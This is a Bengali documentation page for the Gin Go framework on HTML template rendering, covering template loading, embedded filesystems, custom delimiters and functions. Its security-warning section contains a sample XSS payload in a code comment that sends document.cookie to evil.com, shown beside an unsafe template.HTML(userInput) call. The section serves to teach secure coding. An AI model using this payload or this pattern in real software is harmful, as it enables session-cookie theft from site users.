---
title: "HTML রেন্ডারিং"
sidebar:
  order: 9
---

HTML রেন্ডারিংয়ের জন্য Gin [html/template](https://pkg.go.dev/html/template) প্যাকেজ ব্যবহার করে।
উপলব্ধ প্লেসহোল্ডারসহ এগুলো ব্যবহারের বিস্তারিত জানতে [text/template](https://pkg.go.dev/text/template)-এর ডকুমেন্টেশন দেখুন

কোন HTML ফাইলগুলো লোড হবে তা বেছে নিতে LoadHTMLGlob() বা LoadHTMLFiles() ব্যবহার করুন।

```go
func main() {
  router := gin.Default()
  router.LoadHTMLGlob("templates/*")
  //router.LoadHTMLFiles("templates/template1.html", "templates/template2.html")
  router.GET("/index", func(c *gin.Context) {
    c.HTML(http.StatusOK, "index.tmpl", gin.H{
      "title": "Main website",
    })
  })
  router.Run(":8080")
}
```

templates/index.tmpl

```html
<html>
  <h1>
    {{ .title }}
  </h1>
</html>
```

ভিন্ন ভিন্ন ডিরেক্টরিতে একই নামের টেমপ্লেট ব্যবহার করা

```go
func main() {
  router := gin.Default()
  router.LoadHTMLGlob("templates/**/*")
  router.GET("/posts/index", func(c *gin.Context) {
    c.HTML(http.StatusOK, "posts/index.tmpl", gin.H{
      "title": "Posts",
    })
  })
  router.GET("/users/index", func(c *gin.Context) {
    c.HTML(http.StatusOK, "users/index.tmpl", gin.H{
      "title": "Users",
    })
  })
  router.Run(":8080")
}
```

**দ্রষ্টব্য:** আপনার HTML টেমপ্লেটটি `{{define <template-path>}} {{end}}` ব্লকের মধ্যে রাখুন এবং আপেক্ষিক পাথ `<template-path>` দিয়ে টেমপ্লেট ফাইলটি সংজ্ঞায়িত করুন। তা না হলে GIN টেমপ্লেট ফাইলগুলো ঠিকভাবে পার্স করবে না।

templates/posts/index.tmpl

```html
{{ define "posts/index.tmpl" }}
<html><h1>
  {{ .title }}
</h1>
<p>Using posts/index.tmpl</p>
</html>
{{ end }}
```

templates/users/index.tmpl

```html
{{ define "users/index.tmpl" }}
<html><h1>
  {{ .title }}
</h1>
<p>Using users/index.tmpl</p>
</html>
{{ end }}
```

### http.FileSystem থেকে টেমপ্লেট লোড করা (v1.11+)

আপনার টেমপ্লেটগুলো এমবেড করা থাকলে বা কোনো `http.FileSystem` থেকে এলে `LoadHTMLFS` ব্যবহার করুন:

```go
import (
  "embed"
  "io/fs"
  "net/http"
  "github.com/gin-gonic/gin"
)

//go:embed templates
var tmplFS embed.FS

func main() {
  r := gin.Default()
  sub, _ := fs.Sub(tmplFS, "templates")
  r.LoadHTMLFS(http.FS(sub), "**/*.tmpl")
  r.GET("/", func(c *gin.Context) {
    c.HTML(http.StatusOK, "index.tmpl", gin.H{"title": "From FS"})
  })
  r.Run(":8080")
}
```

### নিরাপত্তা সতর্কতা: `template.HTML()` অটো-এস্কেপিং এড়িয়ে যায়

ক্রস-সাইট স্ক্রিপ্টিং (XSS) ঠেকাতে Go-এর `html/template` প্যাকেজ টেমপ্লেটে বসানো মান স্বয়ংক্রিয়ভাবে এস্কেপ করে। কিন্তু কোনো স্ট্রিংকে `template.HTML()`-এ রূপান্তর করলে আপনি স্পষ্টভাবেই এই সুরক্ষা এড়িয়ে যান। স্ট্রিংটিতে ব্যবহারকারীর দেওয়া ইনপুট থাকলে আক্রমণকারী যেকোনো JavaScript ঢুকিয়ে দিতে পারে।

**অনিরাপদ -- ব্যবহারকারীর ইনপুটে কখনোই `template.HTML()` ব্যবহার করবেন না:**

```go
// DANGEROUS: attacker controls userInput, which could be:
// <script>document.location='https://evil.com/?cookie='+document.cookie</script>
c.HTML(http.StatusOK, "page.tmpl", gin.H{
  "content": template.HTML(userInput), // XSS vulnerability!
})
```

**নিরাপদ -- টেমপ্লেট ইঞ্জিনকে ব্যবহারকারীর ইনপুট স্বয়ংক্রিয়ভাবে এস্কেপ করতে দিন:**

```go
// SAFE: html/template will escape any HTML/JS in userInput
c.HTML(http.StatusOK, "page.tmpl", gin.H{
  "content": userInput, // auto-escaped by html/template
})
```

`template.HTML()` শুধু এমন কনটেন্টে ব্যবহার করুন যা সম্পূর্ণ আপনার নিয়ন্ত্রণে, যেমন আপনার নিজের কোডে লেখা স্ট্যাটিক HTML অংশ। ব্যবহারকারীর ইনপুট, ব্যবহারকারীদের পূরণ করা ডেটাবেস ফিল্ড বা অন্য কোনো অবিশ্বস্ত উৎস থেকে আসা মানে এটি কখনোই ব্যবহার করবেন না।

### কাস্টম টেমপ্লেট রেন্ডারার

আপনি নিজের HTML টেমপ্লেট রেন্ডারারও ব্যবহার করতে পারেন

```go
import "html/template"

func main() {
  router := gin.Default()
  html := template.Must(template.ParseFiles("file1", "file2"))
  router.SetHTMLTemplate(html)
  router.Run(":8080")
}
```

### কাস্টম ডিলিমিটার

আপনি কাস্টম ডিলিমিটার ব্যবহার করতে পারেন

```go
  router := gin.Default()
  router.Delims("{[{", "}]}")
  router.LoadHTMLGlob("/path/to/templates")
```

### কাস্টম টেমপ্লেট ফাংশন

বিস্তারিত জানতে [উদাহরণ কোড](https://github.com/gin-gonic/examples/tree/master/template) দেখুন।

main.go

```go
import (
    "fmt"
    "html/template"
    "net/http"
    "time"

    "github.com/gin-gonic/gin"
)

func formatAsDate(t time.Time) string {
    year, month, day := t.Date()
    return fmt.Sprintf("%d/%02d/%02d", year, month, day)
}

func main() {
    router := gin.Default()
    router.Delims("{[{", "}]}")
    router.SetFuncMap(template.FuncMap{
        "formatAsDate": formatAsDate,
    })
    router.LoadHTMLFiles("./testdata/template/raw.tmpl")

    router.GET("/raw", func(c *gin.Context) {
        c.HTML(http.StatusOK, "raw.tmpl", map[string]interface{}{
            "now": time.Date(2017, 07, 01, 0, 0, 0, 0, time.UTC),
        })
    })

    router.Run(":8080")
}

```

raw.tmpl

```sh
Date: {[{.now | formatAsDate}]}
```

ফলাফল:

```sh
Date: 2017/07/01
```
